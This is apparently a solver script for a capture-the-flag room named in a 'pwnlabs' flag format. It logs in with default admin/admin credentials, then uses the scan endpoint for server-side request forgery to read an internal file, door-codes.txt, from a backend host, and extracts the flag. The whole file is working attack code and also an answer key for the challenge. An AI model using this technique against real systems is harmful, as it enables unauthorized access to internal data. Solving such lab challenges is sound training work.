"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

url = sys.argv[1]
web = requests.Session()
print(web.post(url + "/api/login", json={"user": "admin", "password": "admin"}, timeout=10).json())
# The printer reaches the file server, and the file server trusts the printer.
answer = web.post(url + "/api/scan", json={"to": "http://backend:8080/files/door-codes.txt"}, timeout=10).json()
print(answer)
print(re.search(r"pwnlabs\{\w+\}", answer["text"])[0])
